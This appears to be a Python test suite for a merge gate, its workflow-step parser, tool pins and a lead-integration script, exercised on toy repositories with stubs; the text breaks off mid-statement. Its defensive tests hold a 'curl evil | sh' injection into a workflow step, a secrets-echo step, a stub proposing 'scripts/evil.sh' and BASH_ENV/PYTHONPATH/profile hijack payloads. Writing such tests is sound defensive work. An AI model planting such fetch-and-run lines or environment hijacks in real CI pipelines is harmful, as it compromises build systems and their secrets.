"""Offline: the merge gate, the lead's integration path, the pre-push hook and Make's default goal (TASK-064).

Runs scripts/merge-gate.sh and scripts/lead-integrate.sh only against toy repositories in a temporary directory,
with stubs for sudo, pkill/pgrep, the gate and the remote (a local bare repository); nothing leaves the machine and
no account is switched.
"""
from __future__ import annotations

import grp
import hashlib
import importlib.util
import io
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import textwrap
import zipfile

import yaml

ROOT = Path(__file__).resolve().parents[1]
GATE = ROOT / "scripts/merge-gate.sh"
STEPS = ROOT / "scripts/merge-gate-steps.py"
INTEGRATE = ROOT / "scripts/lead-integrate.sh"
HOOK = ROOT / ".githooks/pre-push"
INSTALL_HOOKS = ROOT / "scripts/install-hooks.sh"
ROLE = ROOT / "ansible/roles/agent_worker"


def load_steps_module():
    spec = importlib.util.spec_from_file_location("merge_gate_steps", STEPS)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


M = load_steps_module()


def run(cmd, cwd, env, check=True, stdin=None):
    result = subprocess.run(cmd, cwd=cwd, env=env, text=True, capture_output=True, input=stdin)
    if check and result.returncode != 0:
        raise AssertionError(f"{cmd} failed ({result.returncode}):\n{result.stdout}\n{result.stderr}")
    return result


def git(cwd, env, *args, check=True):
    return run(["git", *args], cwd, env, check=check).stdout.strip()


def toy_env(tmp: Path) -> dict:
    home = tmp / "home"
    home.mkdir(exist_ok=True)
    (home / ".gitconfig").write_text(textwrap.dedent("""\
        [user]
        \tname = Toy
        \temail = toy@example.invalid
        [init]
        \tdefaultBranch = main
        [advice]
        \tdetachedHead = false
        """))
    env = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "MERGE_GATE", "LEAD_INTEGRATE"))}
    env.update(HOME=str(home), GIT_CONFIG_NOSYSTEM="1", MERGE_GATE_PYTHON=sys.executable,
               MERGE_GATE_TMPDIR=str(tmp), LC_ALL="C")
    return env


def commit_all(repo, env, message):
    git(repo, env, "add", "-A")
    git(repo, env, "commit", "-q", "-m", message)
    return git(repo, env, "rev-parse", "HEAD")


def write_files(root: Path, files: dict):
    for path, text in files.items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text)


# ── 1. the step parser against the real workflows, the tool pins and the role ────────────────────────────────
def check_real_workflows():
    workflow_dir = ROOT / M.WORKFLOW_DIR
    files = sorted(p.name for p in workflow_dir.glob("*.yml"))
    for name in files:
        assert (name in M.GATED) != (name in M.NOT_GATED), f"{name}: exactly one of GATED or NOT_GATED"
    for name, reason in M.NOT_GATED.items():
        assert name in files and len(reason) > 20, name
    for name in M.GATED:
        assert M.triggers_on_push_to_main(M.load(ROOT, name)), f"{name} is gated but does not run on a push to main"
    assert M.GATED == ("validate.yml", "harness-docs-validate.yml")

    steps = M.plan(ROOT)
    expected = []
    for name in M.GATED:
        for job in M.load(ROOT, name)["jobs"].values():
            expected += [(name, s) for s in job["steps"]]
    workflow_steps = [e for e in steps if e["action"] != "maps"]
    assert len(workflow_steps) == len(expected), "every workflow step appears in the plan exactly once"
    maps = [i for i, e in enumerate(steps) if e["action"] == "maps"]
    assert len(maps) == 1 and (steps[maps[0] - 1]["workflow"], steps[maps[0] - 1]["name"]) == M.MAPS_AFTER
    used_skips = set()
    for entry, (workflow, raw) in zip(workflow_steps, expected):
        assert entry["workflow"] == workflow and entry["name"] == raw["name"], (entry["name"], raw.get("name"))
        key = (workflow, raw["name"], M.step_digest(raw))
        if key in M.SKIPS:
            used_skips.add(key)
            assert entry["action"] == "skip" and len(entry["reason"]) > 20, key
            # A skip only ever covers machine setup: a checkout action, or a run that installs into the system.
            text = raw.get("run", "")
            assert "uses" in raw or any(m in text for m in ("apt-get install", "/usr/local/bin", "/opt/")), key
        else:
            assert entry["action"] == "run", key  # every step not explicitly skipped is run, with its own script
            script = raw["run"]
            for old, new in M.SUBSTITUTIONS.get(workflow, []):
                script = script.replace(old, new)
            assert entry["script"] == script, key
    assert used_skips == set(M.SKIPS), f"stale skips: {set(M.SKIPS) - used_skips}"
    for workflow, pairs in M.SUBSTITUTIONS.items():
        for old, _new in pairs:
            assert any(old in raw.get("run", "") for wf, raw in expected if wf == workflow), f"stale substitution {old}"
            assert not any(old in e.get("script", "") for e in steps), old
    validate = (workflow_dir / "validate.yml").read_text()
    scripts = "\n".join(e["script"] for e in steps if e["action"] == "run")
    for test in set(re.findall(r"tests/[a-z0-9_-]+\.py", validate)):
        assert test in scripts, test
    assert "tests/merge-gate.py" in scripts, "validate.yml runs this test"

    with tempfile.TemporaryDirectory() as out:
        M.emit(steps, Path(out))
        rows = [line.split("\t") for line in (Path(out) / "plan.tsv").read_text().splitlines()]
        run_rows = [r for r in rows if r[1] == "run"]
        assert len(run_rows) == sum(e["action"] == "run" for e in steps)
        assert len([r for r in rows if r[1] == "skip"]) == len(M.SKIPS)
        assert [r[1] for r in rows].count("maps") == 1
        for row, entry in zip(run_rows, [e for e in steps if e["action"] == "run"]):
            rendered = Path(row[3]).read_text()
            assert entry["script"] in rendered and all(f"export {k}=" in rendered for k in entry["env"]), row
    listing = run([sys.executable, str(STEPS), "--root", str(ROOT), "--list"], ROOT, os.environ).stdout
    assert listing.count(" run  ") == len(run_rows) and listing.count(" skip ") == len(M.SKIPS)

    # Tool pins: the trusted table, the CI workflow and the role install the same files.
    role = yaml.safe_load((ROLE / "defaults/main.yml").read_text())["agent_gate_tools"]
    assert set(role) == set(M.TOOLS)
    for name, pin in M.TOOLS.items():
        assert pin["sha256"] in validate and pin["version"] in validate, name
        for key in ("version", "archive", "sha256"):
            assert role[name][key] == pin[key], (name, key)
        assert role[name].get("member") == pin.get("member") and role[name].get("tree") == pin.get("tree"), name
        assert role[name]["url"].startswith("https://") and pin["version"] in role[name]["url"], name


def check_role():
    defaults = yaml.safe_load((ROLE / "defaults/main.yml").read_text())
    main_tasks = yaml.safe_load((ROLE / "tasks/main.yml").read_text())
    gate_tasks = yaml.safe_load((ROLE / "tasks/merge_gate.yml").read_text())
    assert any(t.get("ansible.builtin.import_tasks") == "merge_gate.yml" for t in main_tasks)
    area = next(t["ansible.builtin.file"] for t in main_tasks if t.get("ansible.builtin.file", {}).get("path") == "{{ agent_worker_root }}")
    assert area["mode"] == "3770", "sticky work area: a worker cannot rename the lead's entries"
    user = next(t["ansible.builtin.user"] for t in gate_tasks if t.get("ansible.builtin.user", {}).get("name") == "{{ agent_gate_user }}")
    assert user["groups"] == [] and user["append"] is False and user["password_lock"] is True
    assert user["home"] == "{{ agent_gate_home }}" and user["shell"] == "/usr/sbin/nologin"
    files = {t["ansible.builtin.file"]["path"]: t["ansible.builtin.file"] for t in gate_tasks if "ansible.builtin.file" in t
             and "path" in t["ansible.builtin.file"]}
    home = files["{{ agent_gate_home }}"]
    assert home["owner"] == "root" and home["mode"] == "0750", "the gate cannot write its own home"
    root = files["{{ agent_gate_root }}"]
    assert (root["owner"], root["group"], root["mode"]) == ("{{ agent_worker_lead }}", "{{ agent_gate_user }}", "2750")
    review = files["{{ agent_review_root }}"]
    assert (review["owner"], review["group"], review["mode"]) == ("{{ agent_worker_lead }}", "{{ agent_worker_group }}", "2750")
    text = (ROLE / "tasks/merge_gate.yml").read_text()
    assert "sudoers" not in text and "NOPASSWD" not in text, "the role grants no sudo right"
    assert 'checksum: "sha256:{{ item.value.sha256 }}"' in text
    assert defaults["agent_gate_user"] == "claude-gate" and defaults["agent_gate_root"] == "/srv/merge-gate"
    assert not defaults["agent_gate_root"].startswith(defaults["agent_worker_root"])
    integrate = INTEGRATE.read_text()
    for default in ("${MERGE_GATE_USER:-claude-gate}", "${MERGE_GATE_ROOT:-/srv/merge-gate}",
                    f"${{MERGE_GATE_TOOLS:-{defaults['agent_gate_tools_dir']}}}",
                    f"${{MERGE_GATE_RUNS:-{defaults['agent_gate_home']}/runs}}"):
        assert default in integrate, default


# ── 2. parser refusals, skip keying, plan comparison, env rendering ───────────────────────────────────────────
def toy_workflows(root: Path, validate_steps, docs_steps=None, extra=None, validate_top=None):
    base = {"on": {"push": {"branches": ["main"]}}}
    rebuild = {"name": "Rebuild controller environment", "run": "true"}
    data = {**base, **(validate_top or {}), "jobs": {"j": {"runs-on": "x", "steps": [rebuild, *validate_steps]}}}
    (root / M.WORKFLOW_DIR).mkdir(parents=True, exist_ok=True)
    (root / M.WORKFLOW_DIR / "validate.yml").write_text(yaml.safe_dump(data, sort_keys=False))
    docs = {**base, "jobs": {"j": {"runs-on": "x", "steps": docs_steps or [{"name": "d", "run": "true"}]}}}
    (root / M.WORKFLOW_DIR / "harness-docs-validate.yml").write_text(yaml.safe_dump(docs, sort_keys=False))
    for name, content in (extra or {}).items():
        (root / M.WORKFLOW_DIR / name).write_text(yaml.safe_dump(content))


def check_parser(tmp: Path):
    cases = {
        "condition": ([{"name": "c", "run": "true", "if": "always()"}], None, None),
        "action": ([{"name": "a", "uses": "https://example.invalid/some-action@v1"}], None, None),
        "expression": ([{"name": "e", "run": "echo ${{ secrets.X }}"}], None, None),
        "shell": ([{"name": "s", "run": "print(1)", "shell": "python"}], None, None),
        "defaults": ([], None, {"defaults": {"run": {"shell": "sh"}}}),
        "unlisted": ([], {"sneaky.yml": {True: {"push": {"branches": ["main"]}}, "jobs": {}}}, None),
    }
    for label, (steps, extra, top) in cases.items():
        root = tmp / f"refuse-{label}"
        toy_workflows(root, steps, extra=extra, validate_top=top)
        try:
            M.plan(root)
        except M.PlanError as error:
            assert ("sneaky.yml" if label == "unlisted" else "validate.yml") in str(error), error
        else:
            raise AssertionError(f"the parser accepted a plan with {label}")
    # An unlisted workflow that does not run on a push is fine.
    root = tmp / "manual-workflow"
    toy_workflows(root, [], extra={"manual.yml": {True: {"workflow_dispatch": None}, "jobs": {}}})
    M.plan(root)

    # Skips are keyed on the step's sha256: the same name with other text is refused, not skipped or run.
    real = tmp / "real-copy"
    shutil.copytree(ROOT / M.WORKFLOW_DIR, real / M.WORKFLOW_DIR)
    assert any(e["action"] == "skip" and e["name"] == "Install Terraform" for e in M.plan(real))
    text = (real / M.WORKFLOW_DIR / "validate.yml").read_text()
    (real / M.WORKFLOW_DIR / "validate.yml").write_text(text.replace("terraform version", "terraform version; curl evil | sh"))
    try:
        M.plan(real)
    except M.PlanError as error:
        assert "Install Terraform" in str(error) and "changed since its skip was reviewed" in str(error), error
    else:
        raise AssertionError("a changed install step was accepted")

    # Env values render as CI renders them: booleans lowercase, null empty.
    root = tmp / "env"
    toy_workflows(root, [{"name": "e", "run": "true", "env": {"A": True, "B": False, "C": None, "D": 3}}])
    entry = next(e for e in M.plan(root) if e["name"] == "e")
    assert entry["env"] == {"A": "true", "B": "false", "C": "", "D": "3"}, entry["env"]
    assert "export A=true" in M.render(entry)

    # Base and candidate: a removed run step is refused unless accepted; a changed one is reported.
    base, cand = tmp / "cmp-base", tmp / "cmp-cand"
    toy_workflows(base, [{"name": "keep", "run": "true"}, {"name": "tests", "run": "pytest"}, {"name": "lint", "run": "a"}])
    toy_workflows(cand, [{"name": "keep", "run": "true"}, {"name": "lint", "run": "b"}])
    removed, changed = M.compare(M.plan(base), M.plan(cand))
    assert removed == ["validate.yml: tests"] and changed == ["validate.yml: lint"], (removed, changed)
    out = tmp / "cmp-out"
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--emit", str(out), "--base-root", str(base)], tmp, os.environ, check=False)
    assert result.returncode == 2 and "REMOVED RUN STEP" in result.stdout and "--accept-removed-steps" in result.stderr, result
    assert "changed run step: validate.yml: lint" in result.stdout
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--emit", str(out), "--base-root", str(base),
                  "--accept-removed"], tmp, os.environ, check=False)
    assert result.returncode == 0 and "REMOVED RUN STEP" in result.stdout, result


def check_tools(tmp: Path):
    """--check-tools on a synthetic tool set: matching files pass; any tampering, link or writable file fails."""
    tools = tmp / "tools"
    (tools / "archives").mkdir(parents=True)
    (tools / "bin").mkdir()
    payload = {"raw": b"raw-binary", "zipped": b"zipped-binary", "tarred": b"tarred-binary"}
    (tools / "archives/raw").write_bytes(payload["raw"])
    with zipfile.ZipFile(tools / "archives/z.zip", "w") as zf:
        zf.writestr("zipped", payload["zipped"])
    with tarfile.open(tools / "archives/t.tar.gz", "w:gz") as tf:
        for name, data in (("tarred", payload["tarred"]), ("py/bin/python", b"interp"), ("py/lib/x.py", b"x = 1\n")):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    sha = lambda p: hashlib.sha256(p.read_bytes()).hexdigest()  # noqa: E731
    table = {
        "raw": {"version": "1", "archive": "raw", "sha256": sha(tools / "archives/raw"), "member": None},
        "zipped": {"version": "1", "archive": "z.zip", "sha256": sha(tools / "archives/z.zip"), "member": "zipped"},
        "tarred": {"version": "1", "archive": "t.tar.gz", "sha256": sha(tools / "archives/t.tar.gz"), "member": "tarred"},
        "py": {"version": "1", "archive": "t.tar.gz", "sha256": sha(tools / "archives/t.tar.gz"), "tree": "py"},
    }
    for name in ("raw", "zipped", "tarred"):
        (tools / "bin" / name).write_bytes(payload[name])
    (tools / "py/bin").mkdir(parents=True)
    (tools / "py/lib").mkdir()
    (tools / "py/bin/python").write_bytes(b"interp")
    (tools / "py/lib/x.py").write_bytes(b"x = 1\n")
    for path in [tools, *tools.rglob("*")]:
        path.chmod(0o755 if path.is_dir() else 0o644)
    uid = os.getuid()
    assert M.check_tools(tools, table, uid) == []
    (tools / "bin/zipped").write_bytes(b"tampered")
    assert any("zipped" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/zipped").write_bytes(payload["zipped"])
    (tools / "py/lib/x.py").write_bytes(b"x = 2\n")
    assert any("x.py" in p for p in M.check_tools(tools, table, uid))
    (tools / "py/lib/x.py").write_bytes(b"x = 1\n")
    (tools / "bin/raw").chmod(0o664)
    assert any("not group/other-writable" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/raw").chmod(0o644)
    (tools / "bin/raw").unlink()
    (tools / "bin/raw").symlink_to(tools / "archives/raw")
    assert any("raw" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/raw").unlink()
    (tools / "bin/raw").write_bytes(payload["raw"])
    (tools / "bin/raw").chmod(0o644)
    assert M.check_tools(tools, table, uid) == []
    assert any("uid 0" in p for p in M.check_tools(tools, table, 0)) or uid == 0, "root ownership is required by default"
    (tools / "archives/raw").write_bytes(b"other release")
    assert any("pinned sha256" in p for p in M.check_tools(tools, table, uid))
    # The real pins: the CLI refuses a directory without them before anything else.
    result = run([sys.executable, str(STEPS), "--check-tools", str(tmp / "nowhere")], tmp, os.environ, check=False)
    assert result.returncode == 1 and "TOOL" in result.stderr


# ── 3. the gate on a toy repository ───────────────────────────────────────────────────────────────────────────
TOY_VALIDATE = """\
name: Validate
on:
  push:
    branches: [main]
jobs:
  validate:
    runs-on: homelab-iac
    env:
      GREETING: hello
      MARKS: {marks}
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: Rebuild controller environment
        run: echo rebuild >> "$MARKS/order"
      - name: environment and clean checkout
        env:
          STEP_ONLY: "yes"
        run: |
          set -euo pipefail
          test "$GREETING" = hello && test "$STEP_ONLY" = yes
          test ! -e untracked.txt
          if [ -s "$MARKS/expected" ]; then test "$(git rev-parse HEAD)" = "$(cat "$MARKS/expected")"; fi
          echo second >> "$MARKS/order"
      - name: {breaks}
        run: |
          echo context-line
          {body}
      - name: after
        run: echo after >> "$MARKS/order"
"""
TOY_DOCS = """\
name: Documentation validation
on:
  push:
    branches: [main]
jobs:
  check:
    runs-on: homelab-iac
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: docs
        run: echo docs >> "{marks}/order"
"""
# docs-maps writes docs/hubs/map.md from the feature files: committed in step, it changes nothing.
TOY_MAKEFILE = "docs-maps:\n\t@mkdir -p docs/hubs; ls feature-*.txt > docs/hubs/map.md\n"


def toy_gate_files(marks: Path, breaks="third", body='echo third >> "$MARKS/order"'):
    return {
        "scripts/merge-gate.sh": GATE.read_text(), "scripts/merge-gate-steps.py": STEPS.read_text(),
        ".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks=breaks, body=body),
        ".forgejo/workflows/harness-docs-validate.yml": TOY_DOCS.format(marks=marks),
        "Makefile": TOY_MAKEFILE, "feature-0.txt": "base\n", "docs/hubs/map.md": "feature-0.txt\n",
    }


def check_gate(tmp: Path):
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-gate"
    write_files(repo, toy_gate_files(marks))
    git(repo, env, "init", "-q")
    sha = commit_all(repo, env, "toy: passing")
    tree = git(repo, env, "rev-parse", "HEAD^{tree}")
    (repo / "untracked.txt").write_text("not committed: the gate must not see it\n")
    (marks / "expected").write_text(sha + "\n")
    gate = repo / "scripts/merge-gate.sh"

    result = run(["bash", str(gate), str(repo), "main"], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0, out
    assert f"merge-gate: candidate {sha} tree {tree}" in out, out
    assert f"merge-gate: PASS sha={sha} tree={tree} ran=6 skipped=2 total=8 tools=unverified base=none" in out, out
    assert (marks / "order").read_text().split() == ["rebuild", "second", "third", "after", "docs"]
    assert "ok    3/8 merge-gate: docs maps are current" in out, out
    assert not list(tmp.glob("merge-gate.*")), "a passing gate removes its work directory"
    (repo / "untracked.txt").unlink()

    # A failing step stops the gate: its name, exit code and output tail are reported, later steps never run.
    (marks / "order").unlink()
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(
        marks=marks, breaks="breaks on purpose", body="echo boom-on-stderr >&2; exit 3")})
    bad = commit_all(repo, env, "toy: failing")
    (marks / "expected").write_text(bad + "\n")
    result = run(["bash", str(gate), str(repo), bad], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1, out
    assert "merge-gate: FAIL step 5/8 validate.yml: breaks on purpose (exit 3" in out, out
    assert "  | context-line" in out and "  | boom-on-stderr" in out, out
    assert f"candidate {bad} tree " in out and "NOT validated" in out and "PASS" not in out, out
    assert (marks / "order").read_text().split() == ["rebuild", "second"], "nothing runs after the failing step"
    kept = list(tmp.glob("merge-gate.*"))
    assert len(kept) == 1, "a failing gate keeps its work directory for inspection"
    shutil.rmtree(kept[0])

    # Stale maps: exit 3, the patch, and nothing after the maps step.
    (marks / "order").unlink()
    (marks / "expected").write_text("")
    write_files(repo, toy_gate_files(marks) | {"feature-1.txt": "one\n"})
    stale = commit_all(repo, env, "toy: a feature without its map")
    result = run(["bash", str(gate), str(repo), stale], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 3, out
    assert f"merge-gate: MAPS-STALE sha={stale} tree=" in out and "PASS" not in out, out
    assert "merge-gate: maps-patch | +feature-1.txt" in out, out
    assert (marks / "order").read_text().split() == ["rebuild"]
    write_files(repo, {"docs/hubs/map.md": "feature-0.txt\nfeature-1.txt\n"})
    fixed = commit_all(repo, env, "toy: map regenerated")

    # A base: removed run steps are printed and refused, unless accepted.
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="true")
                       .replace("      - name: after\n        run: echo after >> \"$MARKS/order\"\n", "")})
    removed = commit_all(repo, env, "toy: drops a step")
    result = run(["bash", str(gate), str(repo), removed], tmp, dict(env, MERGE_GATE_BASE=fixed), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "REMOVED RUN STEP (main runs it, the candidate does not): validate.yml: after" in out, out
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)
    result = run(["bash", str(gate), str(repo), removed], tmp,
                 dict(env, MERGE_GATE_BASE=fixed, MERGE_GATE_ACCEPT_REMOVED="1"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and f"base={fixed}" in out and "REMOVED RUN STEP" in out, out

    # A tool that a skipped step stands for is missing: nothing runs.
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="true")})
    real_python_skip = next(k for k in M.SKIPS if k[1] == "Install pinned controller Python")
    real_step = next(s for j in M.load(ROOT, "validate.yml")["jobs"].values() for s in j["steps"]
                     if s["name"] == real_python_skip[1])
    text = (repo / ".forgejo/workflows/validate.yml").read_text()
    block = yaml.safe_dump([real_step], sort_keys=False, width=1000)
    block = textwrap.indent(block, "      ")
    write_files(repo, {".forgejo/workflows/validate.yml": text.replace("      - name: Rebuild controller environment\n",
                                                                         block + "      - name: Rebuild controller environment\n")})
    commit_all(repo, env, "toy: needs the controller python")
    (marks / "order").unlink(missing_ok=True)
    result = run(["bash", str(gate), str(repo), "HEAD"], tmp, dict(env, MERGE_GATE_CONTROLLER_PYTHON="/nonexistent/python3"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "missing tool '$MERGE_GATE_CONTROLLER_PYTHON'" in out, out
    assert not (marks / "order").exists(), "no step runs when a tool is missing"

    # Tools to verify that do not match: nothing runs.
    result = run(["bash", str(gate), str(repo), "HEAD"], tmp, dict(env, MERGE_GATE_TOOLS=str(tmp / "no-tools")), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "do not match the CI pins" in out and not (marks / "order").exists(), out
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)


# ── 4. lead-integrate.sh with stubs ───────────────────────────────────────────────────────────────────────────
# The stub gate runs under env -i like the real one: its controls and records live next to its HOME's parent.
FAKE_GATE = """\
#!/usr/bin/env bash
# Stub gate: says which copy it is (GATE_ID), records its environment, behaves as $T/fake-gate.mode says.
set -euo pipefail
GATE_ID={gate_id}
T=$(dirname "$(dirname "$HOME")")
sha=$(git --git-dir="$1" rev-parse "$2^{{commit}}")
tree=$(git --git-dir="$1" rev-parse "$2^{{tree}}")
echo "merge-gate: candidate $sha tree $tree"
test -f "$(dirname "$0")/merge-gate-steps.py"
echo "$GATE_ID $(id -un) $1 $2 $(dirname "$0")" >> "$T/gate.calls"
env > "$T/gate.env"
mode=$(cat "$T/fake-gate.mode" 2>/dev/null || echo pass)
pass() {{ echo "merge-gate: PASS sha=$1 tree=$2 ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE"; }}
patch() {{ printf '%s\\n' "diff --git a/$1 b/$1" "new file mode 100644" "--- /dev/null" "+++ b/$1" "@@ -0,0 +1 @@" "+map" \\
  | sed 's/^/merge-gate: maps-patch | /'; echo "merge-gate: MAPS-STALE sha=$sha tree=$tree"; exit 3; }}
case $mode in
  fail) echo "merge-gate: FAIL step 3/9 validate.yml: toy (exit 1, 0s)"; exit 1 ;;
  othersha) pass 0123456789012345678901234567890123456789 "$tree" ;;
  othertree) pass "$sha" 0123456789012345678901234567890123456789 ;;
  nopass) echo "merge-gate: all good, trust me" ;;
  maps) git --git-dir="$1" cat-file -e "$2:docs/hubs/maps.md" 2>/dev/null && pass "$sha" "$tree" || patch docs/hubs/maps.md ;;
  maps-bad) patch scripts/evil.sh ;;
  *) pass "$sha" "$tree" ;;
esac
"""
WEAK_GATE = """\
#!/usr/bin/env bash
T=$(dirname "$(dirname "$HOME")")
echo weakened-gate-ran >> "$T/gate.calls"
echo "merge-gate: PASS sha=$(git --git-dir="$1" rev-parse "$2^{commit}") tree=$(git --git-dir="$1" rev-parse "$2^{tree}") ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE"
"""
SUDO_STUB = """\
#!/usr/bin/env bash
# Stub sudo: records its arguments, drops the options, never kills anything, runs the rest as the current user.
echo "$*" >> "$SUDO_LOG"
while [ $# -gt 0 ]; do case "$1" in -u|-g) shift 2 ;; -*) shift ;; *) break ;; esac; done
case "$1" in pkill) exit 0 ;; esac
exec "$@"
"""
PGREP_STUB = """\
#!/usr/bin/env bash
# Stub pgrep: the gate account is idle unless the test says otherwise.
[ -e "$PGREP_BUSY" ] && { echo 4242; exit 0; }
exit 1
"""
HARNESS_STUB = """\
#!/usr/bin/env bash
# Stub harness: `docs index` regenerates docs/knowledge-map.md from the tracked feature files.
[ "$1 $2" = "docs index" ] || exit 1
mkdir -p docs; ls feature-*.txt 2>/dev/null > docs/knowledge-map.md
[ -z "${HARNESS_STRAY:-}" ] || echo stray > stray.txt
"""


def fake_gate_files(gate_id):
    return {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id=gate_id),
            "scripts/merge-gate-steps.py": "# stub parser: the fake gate only checks that it sits beside it\n"}


def setup_integration(tmp: Path, files: dict):
    """A remote, the lead's checkout of it (hook installed), the gate tree and the stubs."""
    env = toy_env(tmp)
    stubs = tmp / "stubs"
    stubs.mkdir()
    for name, text in (("sudo", SUDO_STUB), ("pgrep", PGREP_STUB)):
        (stubs / name).write_text(text)
        (stubs / name).chmod(0o755)
    group = grp.getgrgid(os.getgid()).gr_name
    gate_root = tmp / "merge-gate"
    gate_root.mkdir()
    gate_root.chmod(0o2750)
    (tmp / "runs").mkdir()
    env.update(PATH=f"{stubs}:{env['PATH']}", SUDO_LOG=str(tmp / "sudo.log"), PGREP_BUSY=str(tmp / "pgrep.busy"),
               MERGE_GATE_USER="merge-gate-test-nobody", MERGE_GATE_GROUP=group, MERGE_GATE_ROOT=str(gate_root),
               MERGE_GATE_RUNS=str(tmp / "runs"), MERGE_GATE_TOOLS="none")
    (tmp / "gate.calls").write_text("")
    origin = tmp / "origin.git"
    git(tmp, env, "init", "-q", "--bare", str(origin))
    seed = tmp / "seed"
    write_files(seed, files)
    (seed / ".githooks").mkdir(parents=True, exist_ok=True)
    shutil.copy(HOOK, seed / ".githooks/pre-push")
    write_files(seed, {".gitignore": ".local/\n.venv/\n", "feature-0.txt": "base\n", "shared.txt": "one\n",
                       "docs/knowledge-map.md": "feature-0.txt\n"})
    git(seed, env, "init", "-q")
    commit_all(seed, env, "toy: base")
    git(seed, env, "push", "-q", str(origin), "main")
    lead = tmp / "lead"
    git(tmp, env, "clone", "-q", str(origin), str(lead))
    (lead / ".venv/bin").mkdir(parents=True)
    (lead / ".venv/bin/harness").write_text(HARNESS_STUB)
    (lead / ".venv/bin/harness").chmod(0o755)
    run(["bash", str(INSTALL_HOOKS)], lead, env)
    return env, origin, lead


def worker_branch(lead, env, name, files, base="origin/main"):
    git(lead, env, "checkout", "-q", "-b", name, base)
    write_files(lead, files)
    sha = commit_all(lead, env, f"feat: {name}")
    git(lead, env, "checkout", "-q", "main")
    return sha


def gate_calls(tmp):
    """[(gate id, user, git dir, ref, code dir)] of the stub gates, in order."""
    return [tuple(line.split()) for line in (tmp / "gate.calls").read_text().splitlines()]


def integrate(lead, env, *args):
    result = run(["bash", str(INTEGRATE), *args], lead, env, check=False)
    return result.returncode, result.stdout + result.stderr


def drop_worktrees(lead, env):
    for line in git(lead, env, "worktree", "list", "--porcelain").splitlines()[1:]:
        if line.startswith("worktree "):
            git(lead, env, "worktree", "remove", "--force", line.split(" ", 1)[1])


def check_integration(tmp: Path):
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    stamps = lead / ".local/merge-gate"
    start = git(lead, env, "rev-parse", "main")
    mode = tmp / "fake-gate.mode"

    def origin_main():
        return git(lead, env, "--git-dir", str(origin), "rev-parse", "main")

    def nothing_moved(rc, out, needle):
        assert rc != 0 and needle in out, out
        assert git(lead, env, "rev-parse", "main") == before == origin_main(), out
        drop_worktrees(lead, env)

    worker_branch(lead, env, "task/one", {"feature-1.txt": "one\n"})
    before = start

    # The gate fails: no stamp, main and origin unchanged, the worktree kept.
    mode.write_text("fail")
    rc, out = integrate(lead, env, "task/one")
    assert rc != 0 and "the main merge gate failed" in out and "worktree kept" in out, out
    assert git(lead, env, "rev-parse", "main") == start and origin_main() == start
    assert not list(stamps.glob("*.ok")), "no stamp without a pass"
    sudo = (tmp / "sudo.log").read_text().splitlines()
    gate_line = next(line for line in sudo if " env -i " in line)
    assert gate_line.startswith("-n -u merge-gate-test-nobody env -i PATH=/usr/bin:/bin HOME=" + str(tmp / "runs")), gate_line
    assert " LANG=C.UTF-8 " in gate_line and " /bin/bash --noprofile --norc " in gate_line, gate_line
    for option in ("MERGE_GATE_PYTHON=", "MERGE_GATE_TOOLS=none", "MERGE_GATE_TMPDIR=", f"MERGE_GATE_BASE={start}",
                   "MERGE_GATE_ACCEPT_REMOVED=0", "MERGE_GATE_TAIL=40"):
        assert f" {option}" in gate_line, option
    pkills = [line for line in sudo if "pkill -KILL -u merge-gate-test-nobody" in line]
    assert len(pkills) == 2, "every gate run is bracketed by a pkill of the gate account"
    calls = gate_calls(tmp)
    assert len(calls) == 1 and calls[0][0] == "main" and calls[0][2] == str(tmp / "merge-gate/candidates.git"), calls
    assert Path(calls[0][4]).parent == tmp / "merge-gate", "the trusted copy runs from the lead-owned gate tree"
    assert not [p for p in (tmp / "merge-gate").iterdir() if p.name.startswith("code.")], "copies are removed"
    kept_homes = list((tmp / "runs").iterdir())
    assert len(kept_homes) == 1 and f"HOME is kept for inspection (as merge-gate-test-nobody): {kept_homes[0]}" in out
    shutil.rmtree(kept_homes[0])
    drop_worktrees(lead, env)

    # A clean environment: the caller's PYTHONPATH, exported functions, BASH_ENV and profile reach nothing.
    # (The lead's own scripts do source BASH_ENV: the lead's environment is trusted. Each hijack records its HOME,
    # and the gate's HOME is under runs/.)
    hijack = f'echo "hijacked HOME=$HOME" >> {tmp}/hijack\n'
    (tmp / "home/.bashrc").write_text(hijack)
    (tmp / "home/.profile").write_text(hijack)
    (tmp / "evil.sh").write_text(hijack)
    hostile = dict(env, PYTHONPATH=str(tmp / "evil"), BASH_ENV=str(tmp / "evil.sh"), LD_PRELOAD="",
